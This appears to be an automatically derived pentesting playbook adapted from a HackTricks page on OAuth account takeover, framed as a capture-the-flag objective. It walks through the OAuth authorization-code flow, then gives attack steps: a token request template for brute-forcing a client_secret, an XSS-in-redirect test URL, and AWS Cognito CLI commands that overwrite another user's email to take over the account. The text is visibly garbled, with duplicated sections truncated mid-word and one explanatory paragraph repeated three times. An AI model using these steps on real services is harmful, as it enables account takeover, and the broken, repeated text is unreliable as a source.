# OAuth to Account takeover

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FADDBFE1221E2D79`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/oauth-to-account-takeover.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/oauth-to-account-takeover.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

OAuth offers various versions, with foundational insights accessible at OAuth 2.0 documentation. This discussion primarily centers on the widely used OAuth 2.0 authorization code grant type, providing an authorization framework that enables an application to access or perform actions on a user's account in another application (the authorization server). Consider a hypothetical website _https://example.com_, designed to showcase all your social media posts, including private ones. To achieve this, OAuth 2.0 is employed. _https://example.com_ will request your permission to access your social media posts. Consequently, a consent screen will appear on _https://socialmedia.com_, outlining the pe

## Concept

OAuth offers various versions, with foundational insights accessible at OAuth 2.0 documentation. This discussion primarily centers on the widely used OAuth 2.0 authorization code grant type, providing an authorization framework that enables an application to access or perform actions on a user's account in another application (the authorization server). Consider a hypothetical website _https://example.com_, designed to showcase all your social media posts, including private ones. To achieve this, OAuth 2.0 is employed. _https://example.com_ will request your permission to access your social media posts. Consequently, a consent screen will appear on _https://socialmedia.com_, outlining the pe

## Objective

Reproduce the documented solution for OAuth to Account takeover and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Flow
- Flow (command 2)
- Flow (command 3)
- XSS in redirect implementation

## Phases

### analysis: Flow

The actual OAuth flow proceeds as follows: 1. You navigate to https://example.com and select the “Integrate with Social Media” button. 2. The site then sends a request to https://socialmedia.com asking for your authorization to let https://example.com’s application access your posts. The request is structured as: 3. You are then presented with a consent page. 4. Following your approval, Social Media sends a response to the redirect_uri with the code and state parameters: 5. https://example.com u

Documented artifact:
https://socialmedia.com/auth
?response_type=code
&client_id=example_clientId
&redirect_uri=https%3A%2F%2Fexample.com%2Fcallback
&scope=readPosts
&state=randomString123

### analysis: Flow (command 2)

The actual OAuth flow proceeds as follows: 1. You navigate to https://example.com and select the “Integrate with Social Media” button. 2. The site then sends a request to https://socialmedia.com asking for your authorization to let https://example.com’s application access your posts. The request is structured as: 3. You are then presented with a consent page. 4. Following your approval, Social Media sends a response to the redirect_uri with the code and state parameters: 5. https://example.com u

Documented artifact:
https://example.com?code=uniqueCode123&state=randomString123

### analysis: Flow (command 3)

The actual OAuth flow proceeds as follows: 1. You navigate to https://example.com and select the “Integrate with Social Media” button. 2. The site then sends a request to https://socialmedia.com asking for your authorization to let https://example.com’s application access your posts. The request is structured as: 3. You are then presented with a consent page. 4. Following your approval, Social Media sends a response to the redirect_uri with the code and state parameters: 5. https://example.com u

Documented artifact:
POST /oauth/access_token
Host: socialmedia.com
...{"client_id": "example_clientId", "client_secret": "example_clientSecret", "code": "uniqueCode123", "grant_type": "authorization_code"}

### analysis: XSS in redirect implementation

As mentioned in this bug bounty report https://blog.dixitaditya.com/2021/11/19/account-takeover-chain.html it might be possible that the redirect URL is being reflected in the response of the server after the user authenticates, being vulnerable to XSS. Possible payload to test:

Documented artifact:
https://app.victim.com/login?redirectUrl=https://app.victim.com/dashboardtest

### exploitation: Client Secret Bruteforce

You can try to bruteforce the client\_secret of a service provider with the identity provider in order to be try to steal accounts.\ The request to BF may look similar to:

Documented artifact:
POST /token HTTP/1.1
content-type: application/x-www-form-urlencoded
host: {target_ip}:3000
content-length: 135
Connection: close

code=77515&redirect_uri=http%3A%2F%2F10.10.10.10%3A3000%2Fcallback&grant_type=authorization_code&client_id=public_client_id&client_secret=[bruteforce]

### analysis: AWS Cognito

In this bug bounty report: https://security.lauritz-holtmann.de/advisories/flickr-account-takeover/ you can see that the token that AWS Cognito gives back to the user might have enough permissions to overwrite the user data. Therefore, if you can change the user email for a different user email, you might be able to take over others accounts. For more detailed info about how to abuse AWS cognito check: {% embed url="https://cloud.hacktricks.xyz/pentesting-cloud/aws-pentesting/aws-unauthenticated

```bash
# Read info of the user
aws cognito-idp get-user --region us-east-1 --access-token eyJraWQiOiJPVj[...]

# Change email address
aws cognito-idp update-user-attributes --region us-east-1 --access-token eyJraWQ[...] --user-attributes Name=email,Value=imaginary@flickr.com
{
    "CodeDeliveryDetailsList": [
        {
            "Destination": "i***@f***.com",
            "DeliveryMedium": "EMAIL",
            "AttributeName": "email"
        }
    ]
}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/oauth-to-account-takeover.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/oauth-to-account-takeover.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
